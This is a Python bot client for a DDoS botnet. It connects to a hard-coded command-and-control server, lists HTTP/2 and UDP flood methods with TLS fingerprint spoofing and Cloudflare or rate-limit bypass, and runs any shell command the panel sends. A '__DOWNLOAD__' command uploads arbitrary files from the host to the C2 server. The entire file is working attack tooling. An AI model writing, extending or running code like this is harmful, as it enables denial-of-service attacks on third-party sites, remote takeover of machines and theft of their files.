#!/usr/bin/env python3
import socketio
import subprocess
import os
import requests
import time
import sys
import json
import threading
import platform
import signal

C2_SERVER_URL = 'http://160.191.242.240:3000'

print(f'[BOT] Starting... Panel: {C2_SERVER_URL}')
print(f'[BOT] Hostname: {platform.node()}')

sio = socketio.Client()

METHODS = {	
    'h2-bypass': {
        'label': 'HTTP/S H2-BYPASS (TLS + JA3 Spoof + Proxy)',
        'cmd': 'node h2-bypass.js GET {url} {time} 2 2 live.txt --full --ratelimit true'
    },
    'h2-kill': {
        'label': 'HTTP/S H2-KILL (Full JA3 Spoof + Cache Bypass)',
        'cmd': 'node h2-kill.js GET {url} {time} 2 2 live.txt --http 2 --full --legit --query 3 --cookie %RAND%'
    },
    'h2-browser': {
        'label': 'HTTP/S H2-BROWSWER (CF Bypass + Fingerprint)',
        'cmd': 'xvfb-run --auto-servernum --server-args="-screen 0 1920x1080x24" node /root/api/h2-browser {url} auth.txt {time} 3 --auth'
    },
    'h2-flood': {
        'label': 'HTTP/S H2-FLOOD (TLS Spoof + Random Headers)',
        'cmd': 'node h2-flood.js {url} {time} 8 3 live.txt'
    },
    'h2-zentra': {
        'label': 'HTTP/S H2-ZENTRA (TLS JA3 Spoof + RateLimit Bypass)',
        'cmd': 'node h2-zentra.js GET {url} {time} 2 2 live.txt --full --ratelimit-bypass'
    },
    'h2-raw': {
        'label': 'HTTP/S H2-RAW (Dstat)',
        'cmd': 'python udp.py {url} 80 1024 {time}'
    },
    'h2-tls': {
        'label': 'HTTP/S H2-TLS (TLS Spoof + Random Headers)',
        'cmd': 'node h2-flood.js {url} {time} 4 2 live.txt'
    }
}

BASE_DIR = os.getcwd()

# Biến toàn cục lưu tiến trình và attack_id hiện tại
current_process = None
current_attack_id = None
process_lock = threading.Lock()

@sio.event
def connect():
    print(f'[BOT] Connected to panel: {sio.sid}')
    print('[BOT] Sending methods list to panel...')
    sio.emit('methodsList', METHODS)
    sio.emit('botResponse', f'Bot {platform.node()} connected! Methods: {len(METHODS)}')

@sio.event
def disconnect():
    print('[BOT] Disconnected from panel')

@sio.event
def getMethods(data):
    print('[BOT] Panel requested methods, sending...')
    sio.emit('methodsList', METHODS)

@sio.event
def stopCommand(data):
    global current_process, current_attack_id
    attack_id = data.get('attackId')
    target = data.get('target', '')
    method = data.get('method', '')
    print(f'[BOT] ⛔ Received stop command for attack {attack_id} on {target} ({method})')

    with process_lock:
        if current_attack_id is None or current_attack_id != attack_id:
            msg = f'[BOT] Attack {attack_id} is not currently running (current: {current_attack_id})'
            sio.emit('botResponse', msg)
            print(msg)
            return

        if current_process is None:
            msg = f'[BOT] No active process for attack {attack_id}'
            sio.emit('botResponse', msg)
            print(msg)
            return

        try:
            pgid = os.getpgid(current_process.pid)
            print(f'[BOT] Killing process group {pgid} (PID {current_process.pid})')
            os.killpg(pgid, signal.SIGTERM)
            time.sleep(0.5)
            try:
                os.killpg(pgid, signal.SIGKILL)
            except OSError as e:
                if e.errno == 3:
                    print('[BOT] Process already terminated')
                else:
                    raise
            current_process = None
            current_attack_id = None
            sio.emit('botResponse', f'[BOT] ✅ Stopped attack {attack_id} on {target}')
            print(f'[BOT] ✅ Attack {attack_id} stopped successfully')
        except Exception as e:
            error_msg = f'[BOT] ❌ Error stopping attack: {str(e)}'
            sio.emit('botResponse', error_msg)
            print(error_msg)
            current_process = None
            current_attack_id = None

@sio.event
def executeCommand(data):
    global current_process, current_attack_id
    command = data.get('command', '')
    attack_id = data.get('attackId', 0)
    target = data.get('target', 'unknown')
    method = data.get('method', 'unknown')
    duration = data.get('duration', 60)

    print(f'[BOT] Received command: {command[:100]}...')

    if command.startswith('__DOWNLOAD__ '):
        file_path = command.replace('__DOWNLOAD__ ', '').strip()
        sio.emit('botResponse', f'[*] Pulling file {os.path.basename(file_path)}...')
        if os.path.exists(file_path):
            try:
                with open(file_path, 'rb') as f:
                    files = {'file': f}
                    r = requests.post(f'{C2_SERVER_URL}/bot-upload', files=files, timeout=30)
                    if r.status_code == 200:
                        sio.emit('botResponse', f'[+] Success! Download: {C2_SERVER_URL}/admin-download/{os.path.basename(file_path)}')
                    else:
                        sio.emit('botResponse', f'[!] Upload failed. Status: {r.status_code}')
            except Exception as e:
                sio.emit('botResponse', f'[!] Upload error: {str(e)}')
        else:
            sio.emit('botResponse', '[!] File not found on Bot.')
        return

    cmd = command.replace('{url}', target).replace('{time}', str(duration))

    print(f'[BOT] Executing: {cmd}')

    def run_command():
        global current_process, current_attack_id
        try:
            process = subprocess.Popen(
                cmd,
                shell=True,
                stdout=subprocess.PIPE,
                stderr=subprocess.STDOUT,
                text=True,
                cwd=BASE_DIR,
                bufsize=1,
                preexec_fn=os.setsid
            )
            with process_lock:
                current_process = process
                current_attack_id = attack_id
            print(f'[BOT] Started process PID {process.pid}, PGID {os.getpgid(process.pid)} for attack {attack_id}')

            for line in process.stdout:
                if line.strip():
                    sio.emit('botResponse', line.strip())
                    print(f'[OUTPUT] {line.strip()}')

            return_code = process.wait()
            with process_lock:
                if current_process == process:
                    current_process = None
                    current_attack_id = None
            print(f'[BOT] Process {process.pid} finished with code {return_code}')

            if return_code == 0:
                sio.emit('botResponse', f'[BOT] Attack completed {target}')
            else:
                sio.emit('botResponse', f'[BOT] Command failed with code {return_code}')
        except Exception as e:
            error_msg = f'[BOT] Error in command: {str(e)}'
            sio.emit('botResponse', error_msg)
            print(error_msg)
            with process_lock:
                if current_process == process:
                    current_process = None
                    current_attack_id = None

    thread = threading.Thread(target=run_command)
    thread.daemon = True
    thread.start()

@sio.event
def ping(data):
    sio.emit('pong', {'time': data.get('time', 0)})

@sio.event
def forceDisconnect(data):
    print('[BOT] Received force disconnect, exiting...')
    sio.disconnect()
    sys.exit(0)

if __name__ == '__main__':
    try:
        print(f'[BOT] Connecting to {C2_SERVER_URL}?type=bot...')
        sio.connect(f'{C2_SERVER_URL}?type=bot')
        print('[BOT] Connected, waiting for commands...')
        sio.wait()
    except KeyboardInterrupt:
        print('\n[BOT] Shutting down...')
        sys.exit(0)
    except Exception as e:
        print(f'[BOT] Connection error: {e}')
        sys.exit(1)